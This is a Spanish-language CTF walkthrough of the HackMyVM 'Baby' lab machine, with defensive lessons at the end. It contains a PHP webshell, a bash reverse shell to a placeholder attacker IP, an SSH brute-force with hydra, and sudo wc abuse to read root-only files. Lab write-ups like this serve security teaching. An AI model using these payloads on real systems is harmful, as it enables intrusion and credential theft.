---
title: "Baby — HackMyVM"
machine: Baby
platform: HackMyVM
os: Linux
difficulty: Easy
vector: "Unrestricted file upload (SMF) → PHP webshell → GECOS hint in /etc/passwd → SSH brute-force (aaa:root) → sudo wc --files0-from"
tags: [file-upload, rce, php-webshell, gecos, hydra, ssh, sudo-wc, gtfobins]
---

Máquina de HackMyVM que combina un gestor de archivos web sin validación de extensiones, una pista oculta en el campo GECOS de `/etc/passwd` y abuso del binario `wc` con permisos `sudo` para leer archivos arbitrarios.
<!--more-->

## 1. RECONICIMIENTO

Primero obtenemos la `IP` de la máquina objetivo, para ello en esta ocasión utilizaremos `nmap`.

```bash
nmap -sn 10.20.2.0/24
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 12:55 -0600
Nmap scan report for 10.20.2.1
Host is up (0.00020s latency).
MAC Address: 52:54:00:12:35:00 (QEMU virtual NIC)
Nmap scan report for 10.20.2.2
Host is up (0.00012s latency).
MAC Address: 52:54:00:12:35:00 (QEMU virtual NIC)
Nmap scan report for 10.20.2.3
Host is up (0.00011s latency).
MAC Address: 08:00:27:A9:45:61 (Oracle VirtualBox virtual NIC)
Nmap scan report for 10.20.2.23
Host is up (0.00033s latency).
MAC Address: 08:00:27:09:D4:2E (Oracle VirtualBox virtual NIC)
Nmap scan report for 10.20.2.22
Host is up.
Nmap done: 256 IP addresses (5 hosts up) scanned in 3.00 seconds
```

La dirección `IP` de nuestra computadora es la `.2.22`, por lo cual enviaremos in `ping` a la dirección `10.20.2.23` para ver su `TTL` y tratar de determinar el SO.

```bash
ping -c 1 10.20.2.23
```

```text
PING 10.20.2.23 (10.20.2.23) 56(84) bytes of data.
64 bytes from 10.20.2.23: icmp_seq=1 ttl=64 time=0.837 ms

--- 10.20.2.23 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.837/0.837/0.837/0.000 ms
```

Con esto comprobamos que el sistema operativo es de tipo Unix, probablemente un Linux, ahora utilizaremos nuevamente `nmap` para hacer un reconocimiento de puertos abiertos

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.20.2.23 -oG allPorts
```

```text
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: 08:00:27:09:D4:2E (Oracle VirtualBox virtual NIC)

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 12.13 seconds
           Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

## 2. ENUMERACIÓN

En esta ocasión el objetivo tiene abiertos dos puertos: `22 y 80`, lanzaremos otro escaneo con `nmap` para enumerar los servicios que se estan ejecutando en esos puertos y verificar
si existe alguna vulnerabilidad conocida que se pueda aprovechar.

```bash
nmap -sCV -p 22,80 10.20.2.23
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 14:38 -0600
Nmap scan report for 10.20.2.23
Host is up (0.00037s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: 08:00:27:09:D4:2E (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

En esta salida de `nmap`, podemos observar que no hay en los servicios que se ejecutan vulnerabilidades reconosibles por el NSE de `nmap`, sin embargo podemos revisar en el navegador
para ver que se esta ejecutando en el servidor apache.

![web]({{'/assets/img/baby/01-web.png'|relative_url}})

Como vemos en el navegador se ejecuta una version de **Simple File Manager (SMF)**, este tipo de aplicacions tinene un fallo clásico, que permite subir archivos
de cualquier extension sin filtrar, por ejemplo un archivo `.php` para ejecución remota de comandos (RCE) directa.

Para comprobarlo vamos a crear un script en **PHP** que subiremos al servidor y posteriormente trataremos de ejecutar comados a traves de el para comprobar esta
vulnerabilidad.

```php
<?php system($_REQUEST['cmd']); ?>
```

Guardamos el script con el nombre de `shell.php` y lo subimos al servidor a traves del explorador de la aplicacion o arrastrando y solttando. Para comprobar
la vulnerabilidad ejecutamos lo sguiente en la barra de direcciones del navegador.

```text
http://10.20.2.23/shell.php?cmd=id
```

Como vemos en la siguiente imagen el comando `id` que se envio a travez de la URL se ha ejecutado de manera satisfactoria.

![web]({{'/assets/img/baby/02-rce.png'|relative_url}})

## 3. Acceso

Tomando este hallazgo en cuenta vamos a tratar de obtener una `shell inversa`,para ello ejecutamos `nc` en una terminal escuchando por el puerto `4444`.

```bash
nc -lvnp 4444
```

Y en la barra de direcciones del navegador lo siguiente.

```text
http://10.20.2.23/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/<TU_IP>/4444+0>%261'
```

Como podemos observar la vulnerabilidad se exploto conexito y ahora hemos obtenido una terminal con el usuario `www-data`. Ahora buscaremos cambiar de usuario 
y posteriormente elevar privilegios.

```text
Connection from 10.20.2.23:40508
bash: cannot set terminal process group (418): Inappropriate ioctl for device
bash: no job control in this shell
www-data@Baby:/var/www/html$
```

Ahora haremos un tratamiento a la terminal para trabajar con ella un poco mejor y tener la mayoria de comandos disponibles.

```python
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Precionamos `Ctrl+Z`

Traemos nuevamente el servicio que pasamos a segundo plano

```bash
stty raw -echo; fg
```

Definimos el tipo de terminal

```bash
export TERM=xterm
```

Ya con el acceso realizaremos una serie de pruebas para tratar de encontrar la `user flag` y `root flag`. Primero verificamos que usuarios existen en el sistema
que puedan ejecutar una terminal.

```bash
cat /etc/passwd
```

```text
root:x:0:0:root:/root:/bin/bash
...
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

Existen además de `root` otros cuatro usuarios que pueden ejecutar una terminal real: `welcome, aaa, bbb, ccc`, tratemos de ver si podemos listar los archivos
que contienen.

```bash
ls -la /home/aaa /home/bbb /home/ccc /home/welcome
```

```text
ls: cannot access '/home/welcome': No such file or directory
ls: cannot open directory '/home/aaa': Permission denied
ls: cannot open directory '/home/bbb': Permission denied
ls: cannot open directory '/home/ccc': Permission denied
```

Como vemos desde el usuario `www-data` no podemos hacer mucho, esta totalmente restringido, sin embargo en la lectura de `passwd` obtenemos una pista que puede 
ser de mucha utilidad `:ps**wd -> root:/home/aaa:` esto podria sugerir la contraseña para el usuario `aaa`, para estar más seguros utilizaremos`hydra`, desde nuestra 
maquina para realizar un ataque de fuerza bruta, hay que recordar que esta abierto el puerto `22` del servicio `ssh`.

Primero creamos un archivo con los nombres de los cuatro usuarios.

```bash
echo -e "welcome\naaa\nbbb\nccc" > users.txt
```

Creamos también un archivo con pistas que hemos encontrado, incluyendo la pista que encontramos en el `GECOS` de `passwd`.

```bash
echo -e "welcome\naaa\nbbb\nccc\nroot\nuser" > pistas.txt
``` 

Ahora para `hydra` utilizaremos los archivos que hemos creado para tratar de encontrar coincidencias de usuario:contraseña.

```bash
hydra -L users.txt -P pistas.txt ssh://10.20.2.23 -t 4 -f
```

```text
...
[DATA] attacking ssh://10.20.2.23:22/
[22][ssh] host: 10.20.2.23   login: aaa   password: root
[STATUS] attack finished for 10.20.2.23 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-10 12:03:35
```

Hemos encontrado `aaa:root` lo que ya se sospechaba desde antes, asi que ahora entraremos pos `ssh`, y posteriormente buscaremos la escalada de privilegios.

```bash
ssh aaa@10.20.2.23 #passwd root
```

```text
Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
aaa@Baby:~$ 
```

Accedimos como aaa, si tratamos de listar nuevamente los archivos de los otros usuarios encontramos.


```bash
ls -la /home/aaa /home/bbb /home/ccc /home/welcome
```

```text
...
drwx------ 2 aaa  aaa  4096 Oct 12  2025 .
drwxr-xr-x 5 root root 4096 Oct 12  2025 ..
-rwx------ 1 aaa  aaa   220 Oct 12  2025 .bash_logout
-rwx------ 1 aaa  aaa  3526 Oct 12  2025 .bashrc
-rwx------ 1 aaa  aaa   807 Oct 12  2025 .profile
ls: cannot open directory '/home/bbb': Permission denied
ls: cannot open directory '/home/ccc': Permission denied
```

En este caso para encontrar ambas banderas tendremos que hacer primero la escalada de privilegios.

## 4. Escalada de Privilegios

Buscamos binarios que se puedan ejecutar con permisos de `root`.

```bash
sudo -l
```

```text
User aaa may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/wc
```

Vemoc que wc se puede ejecutar con permisos de `root` sin necesidad de contraseña, este binario en particular tiene la vulnerabilidad de permitir la 
lectura de cualquier archivo sin requerir contraseña. Podemos aprovechar para tratar de leer las dos banderas.

Usuario

```bash
sudo /usr/bin/wc --files0-from=/home/bbb/user.txt
```

Root

```bash
sudo /usr/bin/wc --files0-from=/root/root.txt
```

En estos archivos se encontrara la informacion que tanto se busca...

## 5. Lecciones Aprendidas

- **File Upload sin validación:** Los gestores de archivos web "simples" (como Simple File Manager) que no validan extensiones son una puerta abierta a RCE. Subir un `shell.php` con `system($_REQUEST['cmd'])` es suficiente para tomar control del servidor web. Siempre validar extensiones, contenido (magic bytes) y renombrar archivos en el servidor.
- **Pistas en el campo GECOS de `/etc/passwd`:** El quinto campo de `/etc/passwd` (GECOS) suele usarse para comentarios o información del usuario. En CTFs (y a veces en entornos reales mal configurados) puede contener pistas como contraseñas o notas. Revisar `cat /etc/passwd` es un paso obligatorio tras obtener acceso inicial.
- **Hydra con listas pequeñas y dirigidas:** Cuando tienes pocos usuarios y pocas contraseñas candidatas, un ataque de fuerza bruta con listas pequeñas (`-L users.txt -P pistas.txt`) es más rápido y silencioso que usar wordlists gigantes como `rockyou.txt`.
- **Abuso de `wc` con sudo (GTFOBins):** El binario `wc` con el parámetro `--files0-from=` permite leer el contenido de cualquier archivo pasado como argumento. Si está en `sudoers` con `NOPASSWD`, es equivalente a tener lectura root. Siempre consultar [GTFOBins](https://gtfobins.github.io/gtfobins/wc/) antes de descartar un binario "inofensivo".
- **Privilegios mínimos en sudo:** Conceder `NOPASSWD` a binarios de lectura/escritura genéricos (`wc`, `cat`, `less`, `vim`) es un error crítico. Usar `sudoedit` o reglas específicas que limiten los archivos accesibles.

## 🎯 Attack Path

<div class="attack-path-graph">
  <div class="ap-node">
    <div class="ap-icon">1</div>
    <div class="ap-label">
      <span class="technique">Unrestricted<br>File Upload</span>
      <span class="target">SMF → shell.php</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">2</div>
    <div class="ap-label">
      <span class="technique">PHP Webshell</span>
      <span class="target">RCE → www-data</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">3</div>
    <div class="ap-label">
      <span class="technique">GECOS Hint<br>+ Hydra</span>
      <span class="target">aaa:root</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">4</div>
    <div class="ap-label">
      <span class="technique">SSH Access</span>
      <span class="target">usuario aaa</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node ap-root">
    <div class="ap-icon">👑</div>
    <div class="ap-label">
      <span class="technique">sudo wc<br>--files0-from</span>
      <span class="target">ROOT (flags)</span>
    </div>
  </div>
</div>
